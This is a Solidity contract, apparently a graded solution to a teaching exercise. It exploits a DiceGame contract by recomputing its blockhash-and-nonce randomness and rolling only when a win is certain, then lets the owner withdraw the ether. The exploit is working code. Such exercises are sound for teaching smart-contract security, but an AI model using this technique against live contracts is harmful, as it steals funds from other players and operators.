pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address payable _to, uint256 _amount) external onlyOwner {
        require(_to != address(0), "Bad address");
        require(address(this).balance >= _amount, "Insufficient balance");

        (bool ok, ) = _to.call{value: _amount}("");
        require(ok, "Withdraw failed");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() external {
        require(address(this).balance >= 0.002 ether, "Need 0.002 ETH");

        bytes32 prevHash = blockhash(block.number - 1);
        uint256 n = diceGame.nonce();

        // IMPORTANT: DiceGame uses address(this) inside DiceGame => DiceGame address
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), n));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "Rigged predicted roll:", roll);

        // Win condition in DiceGame: roll <= 5
        require(roll <= 5, "Not a winning roll");

        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
